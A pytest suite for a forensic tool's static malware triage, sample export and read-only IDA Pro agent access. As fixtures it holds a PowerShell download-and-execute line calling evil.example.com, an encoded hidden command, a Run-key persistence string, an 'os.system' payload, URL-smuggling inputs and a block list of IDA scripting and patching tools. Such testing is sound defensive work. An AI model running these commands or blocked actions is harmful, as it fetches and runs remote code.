"""Sprint 3 Pillar 2: a sample looked at statically, never run.

``static_triage`` reads a PE with pefile from bytes in memory and a script as text, takes off what a script hides
itself under (PowerShell -EncodedCommand, FromBase64String, Base64, hex, reversed text, a single-byte XOR) three
layers down at the most, and keeps every input and output to a size. The MCP tool reads an original again and holds
it to the hash the ledger keeps; ``record_static_finding`` writes the analysis database alone. A person lets a copy
out for IDA Pro (``extract-sample``, the viewer) with the passphrase, as ``<sha256 16>.bin`` beside a ``.meta.json``,
never among the evidence or through a link. An AI agent the viewer starts reaches IDA Pro's MCP only when a person
asks for it at that run and named a loopback address, and then its reading tools alone."""
from __future__ import annotations

import ast
import base64
import builtins
import io
import json
import os
import random
import struct
import subprocess
import sys
from contextlib import closing
from pathlib import Path
from urllib.parse import quote

import pytest

from casestrata.core import (agent_runner, cli, connect, control, ids, local_path, sample, sample_export, seal,
                             static_findings, static_triage, viewer)
from casestrata.core.errors import CaseStrataError
from casestrata.core.ingest.engine import Engine
from casestrata.core.mcp_server import Server
from test_core_engine import PASSPHRASE, case, query  # noqa: F401  (case is a fixture)
from test_core_viewer_human import FAST, call

HERE = Path(__file__).parent
ROOT = HERE.parent
windows = pytest.mark.skipif(os.name != "nt", reason="junctions and the mark of the web are Windows'")

INNER = "IEX (New-Object Net.WebClient).DownloadString('http://evil.example.com/a.ps1'); $c='185.220.101.4'"
ENCODED = base64.b64encode(INNER.encode("utf-16-le")).decode()
IMPORTS = {"kernel32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "IsDebuggerPresent",
                            "GetTickCount"],
           "advapi32.dll": ["RegSetValueExW", "CreateServiceA"],
           "dbghelp.dll": ["MiniDumpWriteDump"],
           "winhttp.dll": ["WinHttpOpen", "WinHttpConnect"]}


# --- a PE made here: two sections, an import directory, a security directory -------------------------------------

def pe(imports=IMPORTS, *, packed: bool = True, signed: bool = True, stamp: int = 1_700_000_000,
       overlay: bytes = b"") -> bytes:
    """A PE32 file (Microsoft PE format): .text (random bytes when ``packed``), .idata with an import directory
    naming ``imports``, a security directory pointing past the sections when ``signed``, then ``overlay``."""
    base = 0x2000
    blob = bytearray(20 * (len(imports) + 1))
    descriptors = []
    for dll, functions in imports.items():
        names = []
        for function in functions:
            if len(blob) % 2:
                blob += b"\x00"
            names.append(base + len(blob))
            blob += struct.pack("<H", 0) + function.encode() + b"\x00"
        name = base + len(blob)
        blob += dll.encode() + b"\x00"
        while len(blob) % 4:
            blob += b"\x00"
        thunks = b"".join(struct.pack("<I", n) for n in names) + bytes(4)
        lookup = base + len(blob)
        blob += thunks
        address = base + len(blob)
        blob += thunks
        descriptors.append((lookup, name, address))
    for index, (lookup, name, address) in enumerate(descriptors):
        struct.pack_into("<IIIII", blob, 20 * index, lookup, 0, 0, name, address)
    idata_raw = (len(blob) + 0x1FF) // 0x200 * 0x200
    blob += bytes(idata_raw - len(blob))
    text = random.Random(7).randbytes(0x200) if packed else b"\xc3" + bytes(0x1FF)
    dos = bytearray(64)
    dos[0:2] = b"MZ"
    struct.pack_into("<I", dos, 0x3C, 64)
    coff = struct.pack("<HHIIIHH", 0x14C, 2, stamp, 0, 0, 224, 0x0102)
    optional = bytearray(224)
    struct.pack_into("<HBB" + "I" * 9 + "H" * 6 + "I" * 4 + "HH" + "I" * 6, optional, 0,
                     0x10B, 14, 0, 0x200, idata_raw, 0, 0x1000, 0x1000, 0x2000, 0x400000, 0x1000, 0x200,
                     6, 0, 0, 0, 6, 0, 0, 0x2000 + ((idata_raw + 0xFFF) // 0x1000) * 0x1000, 0x200, 0, 3, 0,
                     0x100000, 0x1000, 0x100000, 0x1000, 0, 16)
    struct.pack_into("<II", optional, 96 + 8, base, len(blob))                    # the import directory
    security_at = 0x400 + idata_raw
    if signed:
        struct.pack_into("<II", optional, 96 + 32, security_at, 16)              # a file offset, as the format says
    sections = (struct.pack("<8sIIIIIIHHI", b".text", 0x200, 0x1000, 0x200, 0x200, 0, 0, 0, 0, 0x60000020)
                + struct.pack("<8sIIIIIIHHI", b".idata", idata_raw, 0x2000, idata_raw, 0x400, 0, 0, 0, 0, 0xC0000040))
    head = bytes(dos) + b"PE\x00\x00" + coff + bytes(optional) + sections
    out = head + bytes(0x200 - len(head)) + text + bytes(blob)
    if signed:
        out += struct.pack("<IHH", 16, 0x200, 2) + bytes(8)                      # a WIN_CERTIFICATE header
    return out + overlay


def overlay() -> bytes:
    return (b"\x00http://203.0.113.9/x\x00 c2.badhost.ru \x00" + "10.1.2.3".encode() + b"\x00 8.8.4.4 \x00"
            + "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\updater".encode("utf-16-le") + b"\x00\x00"
            + f"powershell.exe -nop -w hidden -enc {ENCODED}".encode() + b"\x00")


# --- static_triage --------------------------------------------------------------------------------------------------

def test_a_pe_is_read_for_entropy_compile_time_imphash_signature_and_the_apis_malware_uses():
    found = static_triage.triage(pe(), "agent.exe")
    assert found["kind"] == "pe" and found["untrusted"] is True and found["cut"] is False
    facts = found["pe"]
    text, = [s for s in facts["sections"] if s["name"] == ".text"]
    assert text["entropy"] >= static_triage.ENTROPY_HIGH and text["high_entropy"] and text["executable"]
    assert facts["high_entropy_sections"] == [".text"]
    assert facts["compile_time"] == "2023-11-14T22:13:20Z"
    assert len(facts["imphash"]) == 32 and facts["authenticode_present"] is True
    assert facts["suspicious_apis"] == {
        "injection": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"], "evasion": ["IsDebuggerPresent"],
        "persistence": ["RegSetValueExW", "CreateServiceA"], "credentials": ["MiniDumpWriteDump"],
        "network": ["WinHttpOpen", "WinHttpConnect"]}
    assert facts["imports"]["functions"] == 10
    plain = static_triage.triage(pe({"kernel32.dll": ["GetTickCount"]}, packed=False, signed=False, stamp=0), "a.exe")
    assert plain["pe"]["high_entropy_sections"] == [] and plain["pe"]["authenticode_present"] is False
    assert plain["pe"]["compile_time"] is None and plain["pe"]["suspicious_apis"] == {}


def test_the_strings_of_a_pe_give_iocs_with_private_addresses_apart_and_a_hidden_command_decoded():
    found = static_triage.triage(pe(overlay=overlay()), "agent.exe")
    iocs = found["iocs"]
    assert "http://203.0.113.9/x" in iocs["url"] and "http://evil.example.com/a.ps1" in iocs["url"]
    assert {"8.8.4.4", "185.220.101.4"} <= set(iocs["ip_public"])
    assert {"10.1.2.3", "203.0.113.9"} <= set(iocs["ip_private"])        # TEST-NET is no public address either
    assert {"c2.badhost.ru", "evil.example.com"} <= set(iocs["domain"])
    assert not any(d.endswith((".dll", ".exe")) for d in iocs["domain"])  # file names are no domains
    assert any("CurrentVersion\\Run\\updater" in r for r in iocs["registry"])   # a UTF-16LE string
    assert any(c.startswith("powershell.exe -nop") for c in iocs["command"])
    assert found["strings"]["utf16le"] >= 1 and found["strings"]["ascii"] >= 5
    layer, = found["decoded"]["layers"]
    assert layer["method"] == "powershell_encoded" and layer["text"] == INNER


@pytest.mark.parametrize("text, method", [
    (f"powershell -EncodedCommand {ENCODED}", "powershell_encoded"),
    (f"powershell.exe -e {ENCODED}", "powershell_encoded"),
    (f"pwsh /enc \"{ENCODED}\"", "powershell_encoded"),
    ("[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('" + ENCODED + "'))", "frombase64string"),
    ("$s = '" + base64.b64encode(INNER.encode()).decode() + "'", "base64"),
    ("$h = '" + INNER.encode().hex() + "'", "hex"),
    ("$r = \"" + INNER[::-1] + "\"; -join $r[-1..-($r.Length)]", "reversed"),
    ("$k = [Convert]::FromBase64String('" + base64.b64encode(bytes(b ^ 0x5A for b in INNER.encode())).decode()
     + "')", "frombase64string+xor(0x5a)"),
])
def test_a_script_is_unwrapped_by_what_it_hides_under(text, method):
    found = static_triage.triage_text(text)
    assert found["untrusted"] is True and found["kind"] == "text"
    layer = found["decoded"]["layers"][0]
    assert layer["method"] == method and "evil.example.com" in layer["text"], found["decoded"]
    assert "evil.example.com" in found["iocs"]["domain"] and "185.220.101.4" in found["iocs"]["ip_public"]


@pytest.mark.parametrize("key", [0x01, 0x20, 0x41, 0x7F, 0xAA])
def test_a_single_byte_xor_is_found_by_its_key(key):
    hidden = bytes(b ^ key for b in b"powershell -nop -c iwr http://10.0.0.5/s.exe -o s.exe")
    layer, = static_triage.triage_text("x " + base64.b64encode(hidden).decode())["decoded"]["layers"]
    assert layer["method"] == f"base64+xor(0x{key:02x})" and layer["text"].startswith("powershell -nop")


def test_layers_stop_at_three_and_what_is_decoded_at_its_limit():
    nested = "the end of it http://deep.example.com/"
    for _ in range(6):
        nested = "x " + base64.b64encode(nested.encode()).decode()
    found = static_triage.triage_text(nested)
    assert [layer["depth"] for layer in found["decoded"]["layers"]] == [1, 2, 3] and found["decoded"]["cut"] is True
    many = " ".join(base64.b64encode(f"{i:06d} ".encode() * 3000).decode() for i in range(40))
    found = static_triage.triage_text(many)
    assert sum(len(layer["text"]) for layer in found["decoded"]["layers"]) <= static_triage.OUT_MAX
    assert found["decoded"]["cut"] is True


def test_an_oversized_input_is_looked_at_only_up_to_its_limit(monkeypatch):
    monkeypatch.setattr(static_triage, "MAX_BYTES", 4096)
    found = static_triage.triage(pe(overlay=b"A" * 100_000), "big.exe")
    assert found["cut"] is True and found["looked_at_bytes"] == 4096 and found["size"] > 100_000
    monkeypatch.setattr(static_triage, "TEXT_MAX", 1000)
    found = static_triage.triage_text("http://a.example.com/ " + "x" * 5000 + " http://b.example.com/")
    assert found["cut"] is True and found["iocs"]["url"] == ["http://a.example.com/"]


@pytest.mark.parametrize("data", [b"MZ" + bytes(100), b"MZ" + os.urandom(5000), b"MZ\x90\x00" + b"\xff" * 300])
def test_a_broken_pe_is_said_and_not_raised(data):
    found = static_triage.triage(data, "broken.exe")
    assert found["kind"] == "pe" and "error" in found["pe"]


def test_nothing_of_the_input_is_run_evaluated_or_imported(monkeypatch):
    import pefile  # noqa: F401  (imported before the builtins are taken away, as any earlier triage would have)

    def refuse(*args, **kwargs):
        raise AssertionError("ran something")
    for name in ("eval", "exec", "compile"):
        monkeypatch.setattr(builtins, name, refuse)
    monkeypatch.setattr(subprocess, "Popen", refuse)
    monkeypatch.setattr(os, "system", refuse)
    monkeypatch.setattr(os, "startfile", refuse, raising=False)
    hostile = "__import__('os').system('calc'); exec(\"print(1)\"); " + f"powershell -enc {ENCODED}"
    static_triage.triage_text(hostile)
    static_triage.triage(pe(overlay=hostile.encode()), "x.exe")
    static_triage.triage(hostile.encode("utf-16-le"), "x.ps1")


def test_the_triage_module_names_no_way_to_run_anything():
    tree = ast.parse((ROOT / "casestrata" / "core" / "static_triage.py").read_text(encoding="utf-8"))
    names = {n.id for n in ast.walk(tree) if isinstance(n, ast.Name)}
    attributes = {n.attr for n in ast.walk(tree) if isinstance(n, ast.Attribute)}
    assert not names & {"eval", "exec", "compile", "__import__", "open"}
    assert not attributes & {"system", "Popen", "startfile", "import_module", "check_output", "call", "spawnv"}
    imported = {a.name.split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names} | \
               {(n.module or "").split(".")[0] for n in ast.walk(tree) if isinstance(n, ast.ImportFrom)}
    assert imported <= {"__future__", "base64", "binascii", "collections", "hashlib", "ipaddress", "itertools", "math",
                        "re", "datetime", "typing", "pefile"}


# --- a case with a sample among its evidence ------------------------------------------------------------------------

def run(case) -> bool:
    return Engine(case, workers=2).run(once=True)


@pytest.fixture
def evidence(case, tmp_path):
    folder = tmp_path / "evidence"
    folder.mkdir()
    (folder / "agent.exe").write_bytes(pe(overlay=overlay()))
    (folder / "run.ps1").write_bytes(f"powershell -enc {ENCODED}\n".encode())
    with closing(connect.open_control(case)) as conn:
        control.request(conn, "register_root", {"path": str(folder), "label": "kape", "source_class": "collection"},
                        requested_by="human", approval_uid="apr_1")
    assert run(case)
    with closing(connect.open_control(case)) as conn:
        control.request(conn, "ingest", {"root_id": 1}, requested_by="human")
    assert run(case)
    return folder


def cite_of(case, name: str) -> str:
    (uid,), = query(case, "SELECT stream_uid FROM streams WHERE lineage LIKE ? AND origin = 'original'", "%/" + name)
    return ids.format_cite("st", bytes(uid))


def mcp(case, name, **arguments):
    with closing(Server(case)) as server:
        reply = server.handle({"jsonrpc": "2.0", "id": 1, "method": "tools/call",
                               "params": {"name": name, "arguments": arguments}})
    return json.loads(reply["result"]["content"][0]["text"]), reply["result"]["isError"]


def analysis_rows(case, sql: str, *args) -> list[tuple]:
    with closing(connect.open_analysis(case, "viewer")) as conn:
        return conn.execute(sql, args).fetchall()


def test_the_mcp_tool_reads_an_original_again_held_to_the_hash_of_the_ledger(case, evidence):
    named = cite_of(case, "agent.exe")
    found, error = mcp(case, "static_triage", stream_uid=named, because="샘플을 본다")
    assert not error and found["untrusted_evidence"] is True
    assert found["stream_uid"] == named and found["kind"] == "pe"
    assert found["sha256"] == __import__("hashlib").sha256((evidence / "agent.exe").read_bytes()).hexdigest()
    assert found["pe"]["suspicious_apis"]["injection"][0] == "VirtualAllocEx"
    script, error = mcp(case, "static_triage", stream_uid=cite_of(case, "run.ps1"))
    assert not error and script["kind"] == "text" and script["decoded"]["layers"][0]["text"] == INNER
    (evidence / "agent.exe").write_bytes(pe())                     # not what the case read any more
    changed, error = mcp(case, "static_triage", stream_uid=named)
    assert error and changed["code"] == "E_INVALID_PARAMS" and changed["detail"]["reason"] == "source_changed"
    assert "VirtualAllocEx" not in json.dumps(changed)


def test_the_mcp_tool_takes_a_text_or_a_stream_and_nothing_else(case, evidence):
    found, error = mcp(case, "static_triage", text=f"cmd.exe /c powershell -enc {ENCODED}")
    assert not error and found["decoded"]["layers"][0]["text"] == INNER and found["untrusted_evidence"] is True
    for arguments in ({}, {"text": "x", "stream_uid": cite_of(case, "run.ps1")}, {"stream_uid": "C:\\Windows\\x.exe"},
                      {"stream_uid": "st:" + "0" * 64}):
        said, error = mcp(case, "static_triage", **arguments)
        assert error and said["code"] in ("E_INVALID_PARAMS", "E_NOT_FOUND"), arguments


def test_a_finding_is_written_to_the_analysis_database_alone_and_held_to_what_the_case_knows(case, evidence):
    named = cite_of(case, "agent.exe")
    before = query(case, "SELECT count(*) FROM streams")
    made, error = mcp(case, "record_static_finding", stream_uid=named, analyzer="ida_pro",
                      summary="원격 스레드로 코드를 주입하고 WinHTTP로 C2에 붙는다",
                      c2_indicators=["c2.badhost.ru", "185.220.101.4"], techniques=["T1055", "T1071.001"],
                      functions=["sub_401000", "0x401200"], severity="high")
    assert not error and made["finding_uid"].startswith("sf_")
    with closing(connect.open_analysis(case, "viewer")) as an, closing(connect.open_evidence(case, "viewer")) as ev:
        listed, = static_findings.listing(an)
        sha = sample.original(ev, named).sha256
    assert listed["analyzer"] == "ida_pro" and listed["target_name"] == "agent.exe" and listed["origin"] == "ai"
    assert listed["sha256"] == sha and listed["severity"] == "high"
    assert listed["techniques"] == ["T1055", "T1071.001"] and listed["c2_indicators"][0] == "c2.badhost.ru"
    assert query(case, "SELECT count(*) FROM streams") == before
    by_hash, error = mcp(case, "record_static_finding", sha256=sha.upper(), analyzer="capa", summary="같은 파일")
    assert not error
    base = {"analyzer": "capa", "summary": "x"}
    for arguments, code in (({**base, "stream_uid": named, "analyzer": "ghidra"}, "E_INVALID_PARAMS"),
                            ({**base, "sha256": "ab" * 32}, "E_NOT_FOUND"),
                            ({**base, "stream_uid": named, "sha256": "ab" * 32}, "E_INVALID_PARAMS"),
                            ({**base, "stream_uid": named, "techniques": ["inject things"]}, "E_INVALID_PARAMS"),
                            ({**base, "stream_uid": named, "cites": ["ev:" + "0" * 32]}, "E_CITE_NOT_FOUND"),
                            (base, "E_INVALID_PARAMS")):
        said, error = mcp(case, "record_static_finding", **arguments)
        assert error and said["code"] == code, (arguments, said)
    assert len(analysis_rows(case, "SELECT 1 FROM static_findings")) == 2


# --- a copy for IDA Pro ---------------------------------------------------------------------------------------------

def passphrase(monkeypatch, text=PASSPHRASE):
    monkeypatch.setattr(sys, "stdin", io.StringIO(text + "\n"))


def test_a_person_lets_a_copy_out_as_bin_with_its_description_and_the_approval_is_kept(
        case, evidence, tmp_path, monkeypatch, capsys):
    out = tmp_path / "samples"
    out.mkdir()
    named = cite_of(case, "agent.exe")
    passphrase(monkeypatch)
    assert cli.main(["extract-sample", str(case), named, "-o", str(out)]) == 0
    said = capsys.readouterr()
    approval_uid, written = said.out.strip().split("\t")
    data = (evidence / "agent.exe").read_bytes()
    sha = __import__("hashlib").sha256(data).hexdigest()
    assert Path(written) == out / f"{sha[:16]}.bin" and Path(written).read_bytes() == data
    meta = json.loads((out / f"{sha[:16]}.meta.json").read_text(encoding="utf-8"))
    assert meta["original_name"] == "agent.exe" and meta["sha256"] == sha and meta["stream"] == named
    assert meta["approval_uid"] == approval_uid and sorted(p.name for p in out.iterdir() if not p.name.startswith(".")) \
        == [f"{sha[:16]}.bin", f"{sha[:16]}.meta.json"]
    (kind, target), = analysis_rows(case, "SELECT target_kind, target_id FROM approvals WHERE approval_uid = ?",
                                    approval_uid)
    assert kind == "ingest_request" and target == f"sample_export:{named}"
    (value,), = analysis_rows(case, "SELECT value_json FROM case_memory WHERE entry_type = 'sample_export'")
    assert json.loads(value)["sha256"] == sha
    if os.name == "nt":
        assert "ZoneId=3" in Path(f"{written}:Zone.Identifier").read_text(encoding="ascii")


def test_a_copy_is_never_written_among_the_evidence_in_the_case_or_without_the_passphrase(
        case, evidence, tmp_path, monkeypatch, capsys):
    named = cite_of(case, "agent.exe")
    for folder in (evidence, case):
        passphrase(monkeypatch)
        assert cli.main(["extract-sample", str(case), named, "-o", str(folder)]) != 0
        assert "E_OUTPUT_UNDER_INPUT" in capsys.readouterr().err
    out = tmp_path / "samples"
    out.mkdir()
    passphrase(monkeypatch, "not the passphrase")
    assert cli.main(["extract-sample", str(case), named, "-o", str(out)]) != 0
    capsys.readouterr()
    assert list(out.iterdir()) == []
    assert analysis_rows(case, "SELECT count(*) FROM case_memory WHERE entry_type = 'sample_export'") == [(0,)]
    (evidence / "agent.exe").write_bytes(pe())                    # changed since it was read
    passphrase(monkeypatch)
    assert cli.main(["extract-sample", str(case), named, "-o", str(out)]) != 0
    assert "source_changed" in capsys.readouterr().err and list(out.iterdir()) == []
    assert analysis_rows(case, "SELECT count(*) FROM approvals WHERE target_id LIKE 'sample_export:%'") == [(0,)]


@windows
def test_a_copy_goes_through_a_junction_on_the_way_but_never_into_one(case, evidence, tmp_path, monkeypatch, capsys):
    real = tmp_path / "real"
    (real / "samples").mkdir(parents=True)
    subprocess.run(["cmd", "/c", "mklink", "/J", str(tmp_path / "dev"), str(real)], check=True, capture_output=True)
    named = cite_of(case, "agent.exe")
    passphrase(monkeypatch)
    assert cli.main(["extract-sample", str(case), named, "-o", str(tmp_path / "dev" / "samples")]) == 0
    capsys.readouterr()
    assert len(list((real / "samples").glob("*.bin"))) == 1
    passphrase(monkeypatch)
    assert cli.main(["extract-sample", str(case), named, "-o", str(tmp_path / "dev")]) != 0     # the junction itself
    assert local_path.LINKED in capsys.readouterr().err


def test_an_ai_cannot_let_a_sample_out():
    """The MCP server never reaches the module that signs a copy out (import boundaries keep seal.sign away)."""
    tree = ast.parse((ROOT / "casestrata" / "core" / "mcp_server.py").read_text(encoding="utf-8"))
    imported = {a.name for n in ast.walk(tree) if isinstance(n, ast.ImportFrom) for a in n.names}
    assert "sample_export" not in imported and "sample" in imported
    sample_tree = ast.parse((ROOT / "casestrata" / "core" / "sample.py").read_text(encoding="utf-8"))
    assert "decide" not in {a.name for n in ast.walk(sample_tree) if isinstance(n, ast.ImportFrom) for a in n.names}


def test_the_viewer_lets_a_copy_out_with_the_passphrase_again(case, evidence, tmp_path):
    server = viewer.serve(case, kdf_params=FAST)
    port = server.server_address[1]
    try:
        token = call(port, "POST", "/api/unlock", body={"passphrase": PASSPHRASE})[1]["token"]
        named = cite_of(case, "agent.exe")
        out = tmp_path / "samples"
        out.mkdir()
        status, shown, _ = call(port, "GET", f"/api/sample?stream={named}&out={quote(str(out))}")
        assert status == 200 and shown["proposal"]["stream"] == named and shown["view_digest"]
        assert shown["proposal"]["destination"] == os.path.realpath(out)          # the folder is signed (patch 9)
        status, body, _ = call(port, "POST", "/api/sample/extract", token=token, match=shown["view_digest"],
                               body={"stream": named, "out": str(out), "passphrase": "wrong"})
        assert status != 200 and list(out.iterdir()) == []
        status, body, _ = call(port, "POST", "/api/sample/extract", token=token, match=shown["view_digest"],
                               body={"stream": named, "out": str(out), "passphrase": PASSPHRASE})
        assert status == 200 and Path(body["file"]).read_bytes() == (evidence / "agent.exe").read_bytes()
        status, body, _ = call(port, "POST", "/api/sample/extract", token=token, match=shown["view_digest"],
                               body={"stream": named, "out": str(evidence), "passphrase": PASSPHRASE})
        assert status != 200 and body["code"] == "E_OUTPUT_UNDER_INPUT"
    finally:
        server.shutdown()
        server.server_close()


# --- IDA Pro beside the case, read-only -----------------------------------------------------------------------------

@pytest.mark.parametrize("url", ["http://127.0.0.1:13337/mcp", "http://localhost:13337/mcp", "http://127.0.0.1:8744/sse",
                                 "http://127.0.0.1:13337"])
def test_ida_is_reached_on_this_pc_alone(url):
    assert agent_runner.ida_url({agent_runner.IDA_ENV: url}) == url


@pytest.mark.parametrize("url", ["http://10.0.0.5:13337/mcp", "https://127.0.0.1:13337/mcp", "http://127.0.0.1/mcp",
                                 "http://127.0.0.1.evil.com:80/mcp", "http://localhost@evil.com:80/mcp",
                                 "http://127.0.0.1:0/mcp", "http://127.0.0.1:70000/mcp", "http://[::1]:13337/mcp",
                                 "http://ida.example.com:13337/mcp", 'http://127.0.0.1:13337/mcp" -c x=1',
                                 "http://127.0.0.1:13337/mcp&calc", "http://0.0.0.0:13337/mcp"])
def test_ida_anywhere_else_is_refused(url):
    with pytest.raises(CaseStrataError) as caught:
        agent_runner.ida_url({agent_runner.IDA_ENV: url})
    assert caught.value.code == "E_INVALID_PARAMS" and caught.value.detail["reason"] == "not_loopback"
    with pytest.raises(CaseStrataError) as caught:
        agent_runner.ida_url({})
    assert caught.value.code == "E_NOT_FOUND"


def codex_tool(server: str, tool: str) -> str:
    return json.dumps({"type": "item.started", "item": {"type": "mcp_tool_call", "server": server, "tool": tool}})


def claude_tool(name: str) -> str:
    return json.dumps({"type": "assistant", "message": {"content": [{"type": "tool_use", "name": name}]}})


WRITES = ["patch_asm", "patch", "put_int", "set_comments", "rename", "define_func", "declare_type", "set_type",
          "dbg_start", "dbg_continue", "start_process", "py_eval", "py_exec_file", "idb_save", "eval", "exec",
          "run_script", "infer_types", "nonexistent_tool"]


def test_a_tool_of_ida_ends_a_run_that_did_not_ask_for_ida():
    codex, claude = agent_runner.ADAPTERS["codex"], agent_runner.ADAPTERS["claude"]
    assert codex.read(codex_tool("ida", "decompile")).kind == agent_runner.BREACH
    assert claude.read(claude_tool("mcp__ida__decompile")).kind == agent_runner.BREACH


@pytest.mark.parametrize("tool", WRITES)
def test_with_ida_its_writing_debugging_and_scripting_tools_still_end_the_run(tool):
    codex, claude = agent_runner.ADAPTERS["codex"], agent_runner.ADAPTERS["claude"]
    assert codex.read(codex_tool("ida", tool), ida=True).kind == agent_runner.BREACH
    assert claude.read(claude_tool(f"mcp__ida__{tool}"), ida=True).kind == agent_runner.BREACH
    assert tool not in agent_runner.IDA_READONLY_TOOLS


def test_with_ida_its_reading_tools_pass_and_other_servers_still_end_the_run():
    codex, claude = agent_runner.ADAPTERS["codex"], agent_runner.ADAPTERS["claude"]
    for tool in ("decompile", "disasm", "xrefs_to", "list_funcs", "imports", "get_string", "survey_binary"):
        assert codex.read(codex_tool("ida", tool), ida=True).kind == "tool"
        assert claude.read(claude_tool(f"mcp__ida__{tool}"), ida=True).kind == "tool"
    assert codex.read(codex_tool("codex_apps", "search"), ida=True).kind == agent_runner.BREACH
    assert claude.read(claude_tool("WebFetch"), ida=True).kind == agent_runner.BREACH


def test_the_command_lines_name_ida_only_when_it_was_asked_for(tmp_path):
    codex, claude = agent_runner.ADAPTERS["codex"], agent_runner.ADAPTERS["claude"]
    url, ida = "http://127.0.0.1:1/mcp", "http://127.0.0.1:13337/mcp"
    plain = codex.command(Path("codex.exe"), url=url, work=tmp_path, thread=None)
    assert not any("mcp_servers.ida" in arg for arg in plain)
    with_ida = codex.command(Path("codex.exe"), url=url, work=tmp_path, thread=None, ida=ida)
    assert f'mcp_servers.ida.url="{ida}"' in with_ida
    enabled, = [a for a in with_ida if a.startswith("mcp_servers.ida.enabled_tools=")]
    assert set(json.loads(enabled.split("=", 1)[1])) == agent_runner.IDA_READONLY_TOOLS
    argv = claude.command(Path("claude.exe"), url=url, work=tmp_path, thread=None, ida=ida)
    allowed = argv[argv.index("--allowedTools") + 1].split(",")
    assert allowed[0] == "mcp__casestrata" and {a.removeprefix("mcp__ida__") for a in allowed[1:]} == \
        agent_runner.IDA_READONLY_TOOLS
    claude.files(url, tmp_path, ida)
    assert json.loads((tmp_path / "mcp.json").read_text(encoding="utf-8"))["mcpServers"]["ida"] == \
        {"type": "http", "url": ida}
    with pytest.raises(CaseStrataError):
        codex.command(Path("codex.exe"), url=url, work=tmp_path, thread=None, ida="http://10.0.0.1:1/mcp")


FAKE_AGENT = HERE / "fake_agent_cli.py"


@pytest.fixture
def agent_case(tmp_path, monkeypatch):
    from query_case import T0, Case, rec
    monkeypatch.setenv("CASESTRATA_AGENT_FAKE", str(FAKE_AGENT))
    monkeypatch.delenv(agent_runner.IDA_ENV, raising=False)
    made = Case(tmp_path)
    made.stream([rec("a", at=T0)], name="Security.evtx")
    yield made
    made.close()


def _settle(runner, wait=60.0) -> dict:
    import time
    deadline = time.monotonic() + wait
    while time.monotonic() < deadline:
        found = runner.status()["run"]
        if found is not None and found["state"] != "running":
            return found
        time.sleep(0.1)
    raise AssertionError(runner.status())


def test_an_agent_run_reaches_ida_only_when_asked_and_named_on_this_pc(agent_case, monkeypatch):
    runner = agent_runner.AgentRunner(agent_case.dir)
    try:
        with pytest.raises(CaseStrataError) as caught:
            runner.start("fake", "ida 함수를 본다", allow_ida=True)
        assert caught.value.code == "E_NOT_FOUND"
        runner.environ[agent_runner.IDA_ENV] = "http://192.168.0.10:13337/mcp"
        with pytest.raises(CaseStrataError) as caught:
            runner.start("fake", "ida 함수를 본다", allow_ida=True)
        assert caught.value.detail["reason"] == "not_loopback"
        runner.environ[agent_runner.IDA_ENV] = "http://127.0.0.1:13337/mcp"
        # the setting alone is not asking: a tool of IDA ends the run
        runner.start("fake", "ida 함수를 본다")
        found = _settle(runner)
        assert found["state"] == "breached" and found["isolation"] == agent_runner.ISOLATION
        # asked for: its reading tool passes, and the run is marked so
        runner.start("fake", "ida 함수를 본다", allow_ida=True, resume=False)
        found = _settle(runner)
        assert found["state"] == "done" and found["isolation"] == agent_runner.ISOLATION_IDA, found["log"]
        clients = [c for (c,) in analysis_rows(agent_case.dir, "SELECT client FROM agent_sessions WHERE session_id = ?",
                                               found["session"])]
        assert clients and f"isolation={agent_runner.ISOLATION_IDA}" in clients[0]
        assert any(f"isolation={agent_runner.ISOLATION_IDA}" in c for (c,) in analysis_rows(
            agent_case.dir, "SELECT client FROM agent_sessions WHERE session_id NOT LIKE 'run_%'"))
        # a tool that would patch the database ends it
        runner.start("fake", "ida-patch 한다", allow_ida=True, resume=False)
        found = _settle(runner)
        assert found["state"] == "breached" and any("patch_asm" in line["text"] for line in found["log"])
    finally:
        runner.close()
